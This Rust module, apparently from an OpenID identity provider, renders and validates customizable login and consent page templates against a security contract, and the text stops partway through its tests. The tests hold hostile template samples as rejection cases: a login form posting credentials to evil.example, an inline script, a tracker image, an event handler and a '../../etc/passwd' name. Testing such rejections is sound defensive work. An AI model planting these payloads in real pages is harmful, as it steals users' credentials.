//! Runtime templates for the hosted pages.
//!
//! The pages are rendered by `minijinja` (a sandboxed Jinja: no file
//! system, no network, no code execution beyond the template language,
//! with a fuel limit against runaway loops), from templates resolved in
//! three layers: an organization's overrides, then the global overrides,
//! then the built-in templates shipped in the binary. Any page — and the
//! `base.html` layout they all extend — can be overridden per scope without
//! recompiling; see `docs/ui-customization.md` for the context each page
//! receives.
//!
//! **The contract.** The OpenID conformance suite and the browser tests
//! drive the pages by the selectors in `docs/ui-contract.md`, and the pages'
//! security depends on a few invariants (a CSRF token in every form, no
//! script, no third-party resources). An override is accepted only after
//! [`validate_override`] rendered every page it affects with fixture data
//! and checked the output against [`contract`]: the required elements are
//! there, every form posts back here with the CSRF token and interaction id,
//! and nothing loads from elsewhere or runs script. A template that breaks
//! the contract is refused with the list of what is wrong.
//!
//! What a template produces depends on the values it is given, so
//! [`serve`] checks a page an override has a part in again, against the
//! values it was rendered with, each time it is shown.
//!
//! The `form_post` response page is deliberately not overridable: it is the
//! one page that carries a script (auto-submit) and posts to a client.

use std::collections::{HashMap, HashSet};
use std::sync::{Arc, Mutex};

use minijinja::{AutoEscape, Environment, UndefinedBehavior};
use scraper::{Html, Selector};
use serde_json::{json, Value};

/// Template instructions a page render may spend (loop iterations, calls);
/// generous for any sane page, fatal for an accidental infinite loop.
const RENDER_FUEL: u64 = 200_000;

/// Largest template source accepted.
pub const MAX_TEMPLATE_BYTES: usize = 64 * 1024;

/// The built-in templates.
pub const BUILT_IN: &[(&str, &str)] = &[
    ("base.html", include_str!("../../templates/base.html")),
    ("login.html", include_str!("../../templates/login.html")),
    ("mfa.html", include_str!("../../templates/mfa.html")),
    (
        "organization.html",
        include_str!("../../templates/organization.html"),
    ),
    ("consent.html", include_str!("../../templates/consent.html")),
    ("error.html", include_str!("../../templates/error.html")),
    ("device.html", include_str!("../../templates/device.html")),
    ("approve.html", include_str!("../../templates/approve.html")),
    ("result.html", include_str!("../../templates/result.html")),
    (
        "required_action.html",
        include_str!("../../templates/required_action.html"),
    ),
    (
        "form_post.html",
        include_str!("../../templates/form_post.html"),
    ),
    ("logout.html", include_str!("../../templates/logout.html")),
    (
        "logged_out.html",
        include_str!("../../templates/logged_out.html"),
    ),
    (
        "frontchannel_logout.html",
        include_str!("../../templates/frontchannel_logout.html"),
    ),
];

/// A hosted page.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash)]
pub enum Page {
    Login,
    Mfa,
    Organization,
    Consent,
    Error,
    /// The `response_mode=form_post` auto-submitting page.
    FormPost,
    /// RFC 8628 verification: enter the code a device shows.
    Device,
    /// CIBA: approve or decline a backchannel request.
    Approve,
    /// The outcome of a device or backchannel decision.
    Result,
    /// The end-session endpoint's confirmation (RP-Initiated Logout).
    Logout,
    /// Signed out (or, after "stay signed in", still signed in).
    LoggedOut,
    /// Signed out, with one iframe per RP's front-channel logout URI and
    /// a script that continues to the RP once they loaded. Not
    /// overridable: it is the one page that frames other origins.
    FrontchannelLogout,
    /// A Keycloak application-initiated action (`kc_action`).
    RequiredAction,
}

impl Page {
    /// Pages a scope may override (plus `base.html`, the layout).
    pub const OVERRIDABLE: [Page; 10] = [
        Page::Login,
        Page::Mfa,
        Page::Organization,
        Page::Consent,
        Page::Error,
        Page::Logout,
        Page::LoggedOut,
        Page::Device,
        Page::Approve,
        Page::Result,
    ];

    pub fn template(self) -> &'static str {
        match self {
            Page::Login => "login.html",
            Page::Mfa => "mfa.html",
            Page::Organization => "organization.html",
            Page::Consent => "consent.html",
            Page::Error => "error.html",
            Page::FormPost => "form_post.html",
            Page::Device => "device.html",
            Page::Approve => "approve.html",
            Page::Result => "result.html",
            Page::Logout => "logout.html",
            Page::LoggedOut => "logged_out.html",
            Page::FrontchannelLogout => "frontchannel_logout.html",
            Page::RequiredAction => "required_action.html",
        }
    }

    /// The `page` value in the template context.
    pub fn name(self) -> &'static str {
        match self {
            Page::Login => "login",
            Page::Mfa => "mfa",
            Page::Organization => "organization",
            Page::Consent => "consent",
            Page::Error => "error",
            Page::FormPost => "form_post",
            Page::Device => "device",
            Page::Approve => "approve",
            Page::Result => "result",
            Page::Logout => "logout",
            Page::LoggedOut => "logged_out",
            Page::FrontchannelLogout => "frontchannel_logout",
            Page::RequiredAction => "required_action",
        }
    }
}

/// The template names an override may replace.
pub fn overridable_template(name: &str) -> bool {
    name == "base.html" || Page::OVERRIDABLE.iter().any(|page| page.template() == name)
}

/// One layer of overrides: template name → source.
pub type Overrides = Vec<(String, String)>;

/// The compiled templates of a scope, and which of them are overrides.
pub struct PageTemplates {
    env: Environment<'static>,
    overridden: HashSet<String>,
}

impl PageTemplates {
    /// Whether an override has a part in `page`: its own template, or the
    /// layout every page that can be customized extends.
    fn customizes(&self, page: Page) -> bool {
        let extends_layout = !matches!(page, Page::FormPost | Page::FrontchannelLogout);
        self.overridden.contains(page.template())
            || (extends_layout && self.overridden.contains("base.html"))
    }
}

/// Compile the templates: built-ins, then each layer in order.
pub fn environment(layers: &[&Overrides]) -> Result<PageTemplates, String> {
    let mut env = Environment::new();
    env.set_auto_escape_callback(|_| AutoEscape::Html);
    env.set_undefined_behavior(UndefinedBehavior::Lenient);
    env.set_fuel(Some(RENDER_FUEL));
    env.set_recursion_limit(64);
    for (name, source) in BUILT_IN {
        env.add_template(name, source)
            .map_err(|e| format!("built-in {name}: {e}"))?;
    }
    let mut overridden = HashSet::new();
    for layer in layers {
        for (name, source) in layer.iter() {
            if !overridable_template(name) {
                return Err(format!("{name} cannot be overridden"));
            }
            env.add_template_owned(name.clone(), source.clone())
                .map_err(|e| format!("{name}: {e}"))?;
            overridden.insert(name.clone());
        }
    }
    Ok(PageTemplates { env, overridden })
}

/// Render `page` with `context`, unchecked.
pub fn render(templates: &PageTemplates, page: Page, context: &Value) -> Result<String, String> {
    templates
        .env
        .get_template(page.template())
        .and_then(|template| template.render(minijinja::Value::from_serialize(context)))
        .map_err(|e| format!("{}: {e}", page.template()))
}

/// Render `page` with `context` to be shown: a page an override has a part
/// in must keep the contract with these values too. `Err` lists what is
/// wrong with it.
pub fn serve(
    templates: &PageTemplates,
    page: Page,
    context: &Value,
) -> Result<String, Vec<String>> {
    let html = render(templates, page, context).map_err(|e| vec![e])?;
    if templates.customizes(page) {
        let problems = check_output(page, &html, context);
        if !problems.is_empty() {
            return Err(problems);
        }
    }
    Ok(html)
}

/// Compiled environments per scope chain, keyed by a fingerprint of the
/// customizations they were built from.
#[derive(Default)]
pub struct TemplateCache {
    entries: Mutex<HashMap<String, (String, Arc<PageTemplates>)>>,
}

impl TemplateCache {
    /// The cached environment for `key`, if built from `fingerprint`.
    pub fn get(&self, key: &str, fingerprint: &str) -> Option<Arc<PageTemplates>> {
        self.entries
            .lock()
            .expect("template cache")
            .get(key)
            .filter(|(cached, _)| cached == fingerprint)
            .map(|(_, env)| env.clone())
    }

    /// Cache `env` for `key` as built from `fingerprint`.
    pub fn insert(&self, key: &str, fingerprint: &str, env: Arc<PageTemplates>) {
        self.entries
            .lock()
            .expect("template cache")
            .insert(key.to_string(), (fingerprint.to_string(), env));
    }

    /// The environment for `key` if its fingerprint is still `fingerprint`,
    /// else one built by `build` (and cached).
    pub fn get_or_build(
        &self,
        key: &str,
        fingerprint: &str,
        build: impl FnOnce() -> Result<PageTemplates, String>,
    ) -> Result<Arc<PageTemplates>, String> {
        if let Some((cached, env)) = self.entries.lock().expect("template cache").get(key) {
            if cached == fingerprint {
                return Ok(env.clone());
            }
        }
        let env = Arc::new(build()?);
        self.entries
            .lock()
            .expect("template cache")
            .insert(key.to_string(), (fingerprint.to_string(), env.clone()));
        Ok(env)
    }
}

// ── the contract ─────────────────────────────────────────────────────────

/// The CSRF token and interaction id the fixture renders with.
pub const FIXTURE_CSRF: &str = "fixture-csrf-7bN2kQ";
pub const FIXTURE_INTERACTION: &str = "0190f1e2-0000-7000-8000-00000000f1c7";

/// The device code, binding message and authorization details the fixture
/// renders with: a consent or approval page must show all of them.
pub const FIXTURE_USER_CODE: &str = "BCDF-GHJK";
pub const FIXTURE_BINDING_MESSAGE: &str = "W4SC";
pub const FIXTURE_DETAIL_TITLE: &str = "Pay BRL 500.00 to Supplier Y";

fn fixture_details() -> Value {
    json!([{
        "type": "https://hekatekey.dev/rar/payment-initiation",
        "name": "Payment",
        "title": FIXTURE_DETAIL_TITLE,
        "fields": [{"label": "Account", "value": "BR15 0000 0000"}],
    }])
}

/// A realistic context for `page`, the shape the real pages get.
pub fn fixture_context(page: Page) -> Value {
    let mut context = json!({
        "page": page.name(),
        "locale": "en",
        "t": super::i18n::strings(super::i18n::Locale::En, &[]),
        "theme": {
            "name": "Fixture Co",
            "layout": "centered",
            "logo_url": "/ui/assets/0190f1e2-7a2b-7c3d-8e4f-5a6b7c8d9e0f",
            "logo_dark_url": null,
            "favicon_url": null,
            "footer_links": [{"label": "Terms", "url": "https://fixture.example/terms"}],
            "social_proof": "Trusted by fixtures everywhere.",
        },
        "urls": {
            "stylesheets": ["/ui/hekatekey.css", "/ui/theme.css?scope=global&v=fixture"],
            "action": format!("/{}", page.name()),
            "restart": "/login?interaction=fixture",
        },
        "interaction": FIXTURE_INTERACTION,
        "csrf": FIXTURE_CSRF,
        "client": {
            "name": "Fixture App",
            "domain": "app.fixture.example",
            "logo_url": null,
            "uri": "https://app.fixture.example",
            "policy_uri": "https://app.fixture.example/privacy",
            "tos_uri": null,
        },
    });
    let extra = match page {
        Page::Login => {
            json!({
                "form": {"email": "ada@fixture.example", "error": "Wrong username or password."},
                "sign_in_with": "username_or_email",
            })
        }
        Page::Mfa => json!({"form": {"error": null}}),
        Page::Organization => json!({
            "form": {"error": null},
            "organizations": [
                {"id": "0190f1e2-0000-7000-8000-000000000001", "name": "Fixture One", "role": "owner"},
                {"id": "0190f1e2-0000-7000-8000-000000000002", "name": "Fixture Two", "role": "member"},
            ],
        }),
        Page::Consent => json!({
            "user": {"email": "ada@fixture.example", "account": "ada@fixture.example", "name": "Ada"},
            "organization": {"name": "Fixture One"},
            "scopes": [
                {"name": "openid", "description": "Confirm your identity"},
                {"name": "email", "description": "See your email address"},
            ],
            "device": {"user_code": FIXTURE_USER_CODE},
            "authorization_details": fixture_details(),
        }),
        Page::Device => json!({
            "form": {"error": null},
            "user_code": FIXTURE_USER_CODE,
            "confirm": true,
        }),
        Page::Approve => json!({
            "user": {"email": "ada@fixture.example", "account": "ada@fixture.example"},
            "organization": {"name": "Fixture One"},
            "agent": {"name": "Fixture Agent", "description": "pays suppliers"},
            "binding_message": FIXTURE_BINDING_MESSAGE,
            "scopes": [{"name": "openid", "description": "Confirm your identity"}],
            "authorization_details": fixture_details(),
            "expires_at": "2026-01-01 12:00 UTC",
            "form": {"error": null},
        }),
        Page::Result => json!({
            "result": {"kind": "device", "outcome": "approved"},
        }),
        Page::Error => json!({
            "error": {"code": "invalid_request", "description": "The application sent an invalid request."},
        }),
        Page::FormPost => {
            json!({"form_post": {"action": "https://app.fixture.example/cb", "fields": [], "nonce": "n"}})
        }
        Page::Logout => json!({
            "user": {"email": "ada@fixture.example", "account": "ada@fixture.example"},
            "problem": "The application's sign-out request could not be verified.",
        }),
        Page::LoggedOut => json!({"cancelled": false, "problem": null}),
        Page::FrontchannelLogout => json!({
            "cancelled": false,
            "problem": null,
            "frontchannel": {
                "frames": ["https://app.fixture.example/fc?iss=x&sid=y"],
                "continue": "https://app.fixture.example/bye?state=s",
                "nonce": "n",
            },
        }),
        Page::RequiredAction => json!({
            "form": {"error": null},
            "action": {"alias": "UPDATE_PASSWORD"},
        }),
    };
    if let (Some(base), Some(extra)) = (context.as_object_mut(), extra.as_object()) {
        for (key, value) in extra {
            base.insert(key.clone(), value.clone());
        }
    }
    context
}

/// The elements a page must contain (CSS selectors), from
/// `docs/ui-contract.md`.
pub fn contract(page: Page) -> &'static [&'static str] {
    match page {
        Page::Login => &[
            "input[name=email]",
            "input[name=password]",
            "button#login-submit",
        ],
        Page::Mfa => &["input[name=code]", "button#mfa-submit"],
        Page::Organization => &["button[name=organization_id]", "#organization-first"],
        Page::Consent => &["button#consent-approve", "button#consent-deny"],
        Page::Error => &["#error"],
        Page::FormPost => &["form[method=post]"],
        Page::Device => &["input[name=user_code]", "button#device-submit"],
        Page::Approve => &["button#approve", "button#deny"],
        Page::Result => &["#result"],
        Page::Logout => &["button#logout-confirm", "button#logout-cancel"],
        Page::LoggedOut => &["#logged-out"],
        Page::FrontchannelLogout => &["#logged-out", "iframe"],
        Page::RequiredAction => &[".ws-title"],
    }
}

fn selector(raw: &str) -> Selector {
    Selector::parse(raw).expect("contract selectors parse")
}

/// Whether a browser on one of these pages resolves `value` to this origin
/// (an absolute path) or to the page itself (nothing). A browser strips
/// control characters and spaces around a URL and drops tabs and line breaks
/// anywhere in it, and reads `\\` as `/`.
fn same_origin(value: &str) -> bool {
    let value: String = value
        .trim_matches(|c: char| c <= ' ')
        .chars()
        .filter(|c| !matches!(c, '\t' | '\n' | '\r'))
        .collect();
    value.is_empty()
        || (value.starts_with('/') && !value.starts_with("//") && !value.contains('\\'))
}

/// `text` with every run of white space as one space.
fn collapsed(text: &str) -> String {
    text.split_whitespace().collect::<Vec<_>>().join(" ")
}

/// What `body` must show of the `authorization_details` of `context`: of
/// each entry its title (the type's name without one) and its fields.
fn shows_details(body: &str, context: &Value) -> bool {
    let shown = |value: &Value| body.contains(&collapsed(value.as_str().unwrap_or_default()));
    let entries = context["authorization_details"].as_array();
    entries.into_iter().flatten().all(|entry| {
        let title = match &entry["title"] {
            Value::Null => &entry["name"],
            title => title,
        };
        let fields = entry["fields"].as_array();
        shown(title) && fields.into_iter().flatten().all(|f| shown(&f["value"]))
    })
}

/// Every contract and safety problem in `html`, rendered for `page` from
/// `context`. A problem says what is wrong, never a value of the context.
pub fn check_output(page: Page, html: &str, context: &Value) -> Vec<String> {
    let document = Html::parse_document(html);
    let mut problems = Vec::new();
    for required in contract(page) {
        if document.select(&selector(required)).next().is_none() {
            problems.push(format!("missing required element `{required}`"));
        }
    }
    let given = |pointer: &str| context.pointer(pointer).and_then(Value::as_str);
    match page {
        Page::Error => {
            let text: String = document
                .select(&selector("#error"))
                .next()
                .map(|element| element.text().collect::<String>())
                .unwrap_or_default();
            if text.trim() != given("/error/code").unwrap_or_default() {
                problems.push("`#error` must contain exactly the error code".to_string());
            }
        }
        Page::Organization => {
            let organizations: Vec<_> = context["organizations"]
                .as_array()
                .into_iter()
                .flatten()
                .filter_map(|organization| organization["id"].as_str())
                .collect();
            let buttons: Vec<_> = document
                .select(&selector("button[name=organization_id]"))
                .filter_map(|button| button.value().attr("value"))
                .collect();
            if buttons != organizations {
                problems.push(
                    "one `button[name=organization_id]` per organization, in order, with the id as value"
                        .to_string(),
                );
            }
            let first = document
                .select(&selector("#organization-first"))
                .next()
                .and_then(|element| element.value().attr("value"));
            if first != organizations.first().copied() {
                problems.push(
                    "`#organization-first` must be the first organization's button".to_string(),
                );
            }
        }
        Page::Consent | Page::Approve => {
            let body = collapsed(&document.root_element().text().collect::<String>());
            let shows =
                |pointer: &str| given(pointer).is_none_or(|value| body.contains(&collapsed(value)));
            let what = if page == Page::Consent {
                "the consent page"
            } else {
                "the approval page"
            };
            if !shows("/client/name") {
                problems.push(format!("{what} must show the client's name"));
            }
            if !shows("/client/domain") {
                problems.push(format!("{what} must show the client's domain"));
            }
            // RFC 9396 §3.1: the details are part of the question.
            if !shows_details(&body, context) {
                problems.push(format!(
                    "{what} must show authorization_details (each entry's title and fields)"
                ));
            }
            if page == Page::Consent && !shows("/device/user_code") {
                problems.push(
                    "the consent page must show a device's user code (`device.user_code`, RFC 8628 §5.4)"
                        .to_string(),
                );
            }
            if page == Page::Approve && !shows("/binding_message") {
                problems.push(
                    "the approval page must show the binding message (`binding_message`)"
                        .to_string(),
                );
            }
        }
        Page::Device => {
            let prefilled = document
                .select(&selector("input[name=user_code]"))
                .next()
                .and_then(|input| input.value().attr("value"))
                .unwrap_or_default();
            if prefilled != given("/user_code").unwrap_or_default() {
                problems.push(
                    "`input[name=user_code]` must be prefilled with `user_code` (RFC 8628 §3.3.1)"
                        .to_string(),
                );
            }
        }
        _ => {}
    }
    // Every form posts back to this origin with the CSRF token and the
    // interaction id.
    let forms: Vec<_> = document.select(&selector("form")).collect();
    let needs_form = !matches!(
        page,
        Page::Error | Page::FormPost | Page::LoggedOut | Page::FrontchannelLogout | Page::Result
    ) && context["action"]["deleted"] != json!(true);
    if needs_form && forms.is_empty() {
        problems.push("the page has no form".to_string());
    }
    if page != Page::FormPost && page != Page::FrontchannelLogout {
        for form in &forms {
            let method = form.value().attr("method").unwrap_or_default();
            if !method.eq_ignore_ascii_case("post") {
                problems.push("every form must use method=\"post\"".to_string());
            }
            if !same_origin(form.value().attr("action").unwrap_or_default()) {
                problems.push("every form must post to this origin".to_string());
            }
            let has = |name: &str, value: &str| {
                form.select(&selector(&format!("input[type=hidden][name={name}]")))
                    .any(|input| input.value().attr("value") == Some(value))
            };
            if !has("csrf", given("/csrf").unwrap_or_default()) {
                problems.push(
                    "every form must carry `<input type=hidden name=csrf value=\"{{ csrf }}\">`"
                        .to_string(),
                );
            }
            if !has("interaction", given("/interaction").unwrap_or_default()) {
                problems.push(
                    "every form must carry `<input type=hidden name=interaction value=\"{{ interaction }}\">`"
                        .to_string(),
                );
            }
        }
    }
    if page != Page::FrontchannelLogout {
        problems.extend(safety_problems(page, &document));
    }
    problems.sort();
    problems.dedup();
    problems
}

/// No script, no event handlers, no embedded or third-party resources.
fn safety_problems(page: Page, document: &Html) -> Vec<String> {
    let mut problems = Vec::new();
    for forbidden in [
        "iframe", "frame", "object", "embed", "applet", "base", "style", "portal", "noscript",
    ] {
        if document.select(&selector(forbidden)).next().is_some() {
            problems.push(format!("`<{forbidden}>` is not allowed"));
        }
    }
    if page != Page::FormPost && document.select(&selector("script")).next().is_some() {
        problems.push("`<script>` is not allowed".to_string());
    }
    if document
        .select(&selector("meta[http-equiv]"))
        .next()
        .is_some()
    {
        problems.push("`<meta http-equiv>` is not allowed".to_string());
    }
    for element in document.select(&selector("*")) {
        let name = element.value().name();
        for (attr, value) in element.value().attrs() {
            let attr = attr.to_ascii_lowercase();
            let lower = value.trim().to_ascii_lowercase();
            if attr.starts_with("on") {
                problems.push("event handler attributes are not allowed".to_string());
            }
            if attr == "formmethod" && !value.eq_ignore_ascii_case("post") {
                problems.push("a button may not change its form's method".to_string());
            }
            if attr == "style" {
                problems.push(
                    "inline `style` attributes are not allowed (use the custom stylesheet)"
                        .to_string(),
                );
            }
            if lower.starts_with("javascript:") || lower.starts_with("vbscript:") {
                problems.push(format!("`{attr}` may not be a script URL"));
            }
            let loads = matches!(
                attr.as_str(),
                "src" | "poster" | "data" | "background" | "formaction" | "action" | "xlink:href"
            ) || (attr == "href" && name == "link")
                || (attr == "srcset");
            if loads && page != Page::FormPost {
                let urls: Vec<&str> = if attr == "srcset" {
                    value
                        .split(',')
                        .filter_map(|candidate| candidate.split_whitespace().next())
                        .collect()
                } else {
                    vec![value]
                };
                if urls.iter().any(|url| !same_origin(url)) {
                    problems.push(format!(
                        "`<{name} {attr}>` must load from this origin (a path like /ui/assets/...)"
                    ));
                }
            }
            if attr == "href" && name == "a" && lower.starts_with("data:") {
                problems.push("links may not be data: URLs".to_string());
            }
        }
    }
    problems
}

/// Validate a candidate override: build the environment `layers` +
/// `candidate` and check every page it can affect. `Err` lists every
/// problem found.
pub fn validate_override(
    layers: &[&Overrides],
    candidate: (&str, &str),
) -> Result<(), Vec<String>> {
    let (name, source) = candidate;
    if !overridable_template(name) {
        return Err(vec![format!(
            "`{name}` cannot be overridden; overridable: base.html, login.html, mfa.html, organization.html, consent.html, error.html, logout.html, logged_out.html, device.html, approve.html, result.html"
        )]);
    }
    if source.len() > MAX_TEMPLATE_BYTES {
        return Err(vec![format!(
            "the template is larger than {MAX_TEMPLATE_BYTES} bytes"
        )]);
    }
    let candidate_layer: Overrides = vec![(name.to_string(), source.to_string())];
    let mut all: Vec<&Overrides> = layers.to_vec();
    all.push(&candidate_layer);
    let env = environment(&all).map_err(|e| vec![e])?;
    let pages: Vec<Page> = if name == "base.html" {
        let mut pages = Page::OVERRIDABLE.to_vec();
        pages.push(Page::RequiredAction);
        pages
    } else {
        Page::OVERRIDABLE
            .into_iter()
            .filter(|page| page.template() == name)
            .collect()
    };
    let mut problems = Vec::new();
    for page in pages {
        let fixture = fixture_context(page);
        match render(&env, page, &fixture) {
            Ok(html) => problems.extend(
                check_output(page, &html, &fixture)
                    .into_iter()
                    .map(|problem| format!("{}: {problem}", page.template())),
            ),
            Err(e) => problems.push(e),
        }
    }
    if problems.is_empty() {
        Ok(())
    } else {
        Err(problems)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn every_built_in_page_satisfies_the_contract() {
        let env = environment(&[]).unwrap();
        for page in Page::OVERRIDABLE {
            let html = render(&env, page, &fixture_context(page)).unwrap();
            assert_eq!(
                check_output(page, &html, &fixture_context(page)),
                Vec::<String>::new(),
                "{page:?}"
            );
        }
        let html = render(&env, Page::FormPost, &fixture_context(Page::FormPost)).unwrap();
        assert!(check_output(Page::FormPost, &html, &fixture_context(Page::FormPost)).is_empty());
        let html = render(
            &env,
            Page::FrontchannelLogout,
            &fixture_context(Page::FrontchannelLogout),
        )
        .unwrap();
        assert!(check_output(
            Page::FrontchannelLogout,
            &html,
            &fixture_context(Page::FrontchannelLogout)
        )
        .is_empty());
    }

    #[test]
    fn a_compliant_override_is_accepted_and_used() {
        let login = r#"{% extends "base.html" %}{% block content %}
            <h1 class="acme">{{ t["login.heading"] }} — Acme</h1>
            <form method="post" action="{{ urls.action }}">
              <input type="hidden" name="interaction" value="{{ interaction }}">
              <input type="hidden" name="csrf" value="{{ csrf }}">
              <input name="email" type="email"><input name="password" type="password">
              <button id="login-submit">Go</button>
            </form>{% endblock %}"#;
        validate_override(&[], ("login.html", login)).unwrap();
        let layer: Overrides = vec![("login.html".into(), login.into())];
        let env = environment(&[&layer]).unwrap();
        let html = render(&env, Page::Login, &fixture_context(Page::Login)).unwrap();
        assert!(html.contains("— Acme"));
    }

    #[test]
    fn overrides_that_break_the_contract_or_the_rules_are_refused() {
        let cases = [
            // The submit button's id changed.
            r#"<form method="post" action="/login"><input type="hidden" name="csrf" value="{{ csrf }}"><input type="hidden" name="interaction" value="{{ interaction }}"><input name="email"><input name="password"><button id="go">Go</button></form>"#,
            // No CSRF token.
            r#"<form method="post" action="/login"><input type="hidden" name="interaction" value="{{ interaction }}"><input name="email"><input name="password"><button id="login-submit">Go</button></form>"#,
            // Inline script.
            r#"<form method="post" action="/login"><input type="hidden" name="csrf" value="{{ csrf }}"><input type="hidden" name="interaction" value="{{ interaction }}"><input name="email"><input name="password"><button id="login-submit">Go</button></form><script>steal()</script>"#,
            // A third-party image.
            r#"<img src="https://tracker.example/p.gif"><form method="post" action="/login"><input type="hidden" name="csrf" value="{{ csrf }}"><input type="hidden" name="interaction" value="{{ interaction }}"><input name="email"><input name="password"><button id="login-submit">Go</button></form>"#,
            // Posting credentials elsewhere.
            r#"<form method="post" action="https://evil.example/collect"><input type="hidden" name="csrf" value="{{ csrf }}"><input type="hidden" name="interaction" value="{{ interaction }}"><input name="email"><input name="password"><button id="login-submit">Go</button></form>"#,
            // An event handler.
            r#"<form method="post" action="/login" onsubmit="x()"><input type="hidden" name="csrf" value="{{ csrf }}"><input type="hidden" name="interaction" value="{{ interaction }}"><input name="email"><input name="password"><button id="login-submit">Go</button></form>"#,
            // Does not compile.
            r#"{% for x in %}"#,
            // Loops forever.
            r#"{% for i in range(100000) %}{% for j in range(100000) %}x{% endfor %}{% endfor %}"#,
        ];
        for source in cases {
            assert!(
                validate_override(&[], ("login.html", source)).is_err(),
                "accepted: {source}"
            );
        }
        assert!(validate_override(&[], ("form_post.html", "x")).is_err());
        assert!(validate_override(&[], ("../../etc/passwd", "x")).is_err());
    }

    #[test]
    fn a_base_layout_override_is_checked_against_every_page() {
        let base = r#"<!doctype html><html><body><main>{% block content %}{% endblock %}</main><img src="https://cdn.example/logo.png"></body></html>"#;
        let problems = validate_override(&[], ("base.html", base)).unwrap_err();
        assert!(problems.iter().any(|p| p.starts_with("login.html")));
        assert!(problems.iter().any(|p| p.starts_with("consent.html")));
        let good = r#"<!doctype html><html lang="{{ locale }}"><head><title>x</title></head><body><main>{% block content %}{% endblock %}</main></body></html>"#;
        validate_override(&[], ("base.html", good)).unwrap();
    }

    /// The sign-in page with `form` in it, as one layer of overrides.
    fn login_layer(form: &str) -> Overrides {
        let source =
            format!("{{% extends \"base.html\" %}}{{% block content %}}{form}{{% endblock %}}");
        vec![("login.html".into(), source)]
    }

    const LOGIN_FORM: &str = r#"<form method="post" action="{{ urls.action }}"><input type="hidden" name="csrf" value="{{ csrf }}"><input type="hidden" name="interaction" value="{{ interaction }}"><input name="email"><input name="password"><button id="login-submit">Go</button></form>"#;

    /// [`fixture_context`] with other values, as a real page has.
    fn live_context(page: Page) -> Value {
        let mut context = fixture_context(page);
        context["interaction"] = json!("0190f1e2-0000-7000-8000-0000000000aa");
        context["csrf"] = json!("another-token");
        context
    }

    #[test]
    fn a_page_is_checked_with_the_values_it_is_served_with() {
        let page = Page::Login;
        let kept = environment(&[&login_layer(LOGIN_FORM)]).unwrap();
        serve(&kept, page, &fixture_context(page)).unwrap();
        serve(&kept, page, &live_context(page)).unwrap();

        // Keeps the contract with the fixture's values only.
        let elsewhere = LOGIN_FORM.replace("{{ urls.action }}", "https://other.example/");
        let source = format!(
            "{{% if interaction == \"{FIXTURE_INTERACTION}\" %}}{LOGIN_FORM}{{% else %}}{elsewhere}{{% endif %}}"
        );
        let layer = login_layer(&source);
        validate_override(&[], ("login.html", &layer[0].1)).unwrap();
        let templates = environment(&[&layer]).unwrap();
        serve(&templates, page, &fixture_context(page)).unwrap();
        let problems = serve(&templates, page, &live_context(page)).unwrap_err();
        assert_eq!(
            problems,
            [
                "every form must post to this origin",
                "`<form action>` must load from this origin (a path like /ui/assets/...)"
            ]
            .map(String::from)
            .into_iter()
            .rev()
            .collect::<Vec<_>>()
        );
    }

    #[test]
    fn a_layout_override_is_checked_on_every_page_that_extends_it() {
        let base = format!(
            r#"<!doctype html><html><body>{{% block content %}}{{% endblock %}}{{% if csrf != "{FIXTURE_CSRF}" %}}<img src="https://other.example/x.png">{{% endif %}}</body></html>"#
        );
        validate_override(&[], ("base.html", &base)).unwrap();
        let layer: Overrides = vec![("base.html".into(), base)];
        let templates = environment(&[&layer]).unwrap();
        for page in Page::OVERRIDABLE.into_iter().chain([Page::RequiredAction]) {
            assert!(
                serve(&templates, page, &live_context(page)).is_err(),
                "{page:?}"
            );
        }
        for page in [Page::FormPost, Page::FrontchannelLogout] {
            serve(&templates, page, &live_context(page)).unwrap();
        }
    }

    #[test]
    fn a_layout_override_keeps_the_contract_whatever_a_page_is_about() {
        let base = r#"<!doctype html><html><body>{% block content %}{% endblock %}</body></html>"#;
        let layer: Overrides = vec![("base.html".into(), base.into())];
        let templates = environment(&[&layer]).unwrap();
        let ok = |page: Page, change: &dyn Fn(&mut Value)| {
            let mut context = live_context(page);
            change(&mut context);
            assert_eq!(serve(&templates, page, &context).err(), None, "{page:?}");
        };
        ok(Page::Error, &|c| {
            c["error"]["code"] = json!("access_denied")
        });
        ok(Page::Organization, &|c| {
            c["organizations"] = json!([{"id": "0190f1e2-0000-7000-8000-0000000000bb", "name": "A", "role": "member"}]);
        });
        ok(Page::Consent, &|c| {
            c["client"] = json!({"name": "Tom  &\n<Co>", "domain": null});
            c["device"] = Value::Null;
            c["authorization_details"] = json!([{"type": "t", "name": "t", "title": null, "fields": [{"label": "a", "value": "x\r\ny"}]}]);
        });
        ok(Page::Consent, &|c| c["authorization_details"] = Value::Null);
        ok(Page::Approve, &|c| {
            c["binding_message"] = Value::Null;
            c["authorization_details"] = json!([]);
        });
        ok(Page::Device, &|c| {
            c["interaction"] = json!("");
            c["user_code"] = Value::Null;
        });
        ok(Page::RequiredAction, &|c| {
            c["action"] = json!({"alias": "delete_account", "deleted": true});
        });
        ok(Page::RequiredAction, &|c| {
            c["action"] = json!({"alias": "CONFIGURE_TOTP", "initiated": true});
            c["totp"] = json!({"secret": "S", "url": "otpauth://totp/x"});
        });
    }

    #[test]
    fn a_person_sees_what_they_approve() {
        let form = r#"{{ client.name }} {{ client.domain }} {{ device.user_code }}{% for entry in authorization_details %}{{ entry.title }}{% endfor %}<form method="post" action="/consent"><input type="hidden" name="csrf" value="{{ csrf }}"><input type="hidden" name="interaction" value="{{ interaction }}"><button id="consent-deny">No</button><button id="consent-approve">Yes</button></form>"#;
        let problems = validate_override(&[], ("consent.html", form)).unwrap_err();
        assert_eq!(problems.len(), 1, "{problems:?}");
        assert!(problems[0].contains("title and fields"));
        let shown = form.replace(
            "{{ entry.title }}",
            "{{ entry.title }}{% for f in entry.fields %}{{ f.value }}{% endfor %}",
        );
        validate_override(&[], ("consent.html", &shown)).unwrap();
    }

    #[test]
    fn a_form_and_its_buttons_post_to_this_origin_only() {
        let action = |url: &str| LOGIN_FORM.replace("{{ urls.action }}", url);
        let button =
            |attributes: &str| LOGIN_FORM.replace("<button", &format!("<button {attributes}"));
        let outside = |attributes: &str| {
            let form = LOGIN_FORM.replace("<form", "<form id=\"f\"");
            format!("{form}<button form=\"f\" {attributes}>Go</button>")
        };
        let checked = |form: &str| {
            let layer = login_layer(form);
            validate_override(&[], ("login.html", &layer[0].1))
        };
        for form in [
            action("/login"),
            action(" /login\n"),
            action(""),
            button("formaction=\"/login\" formmethod=\"post\""),
            outside("formaction=\"/login\""),
        ] {
            assert_eq!(checked(&form), Ok(()), "{form}");
        }
        for url in [
            "https://other.example/",
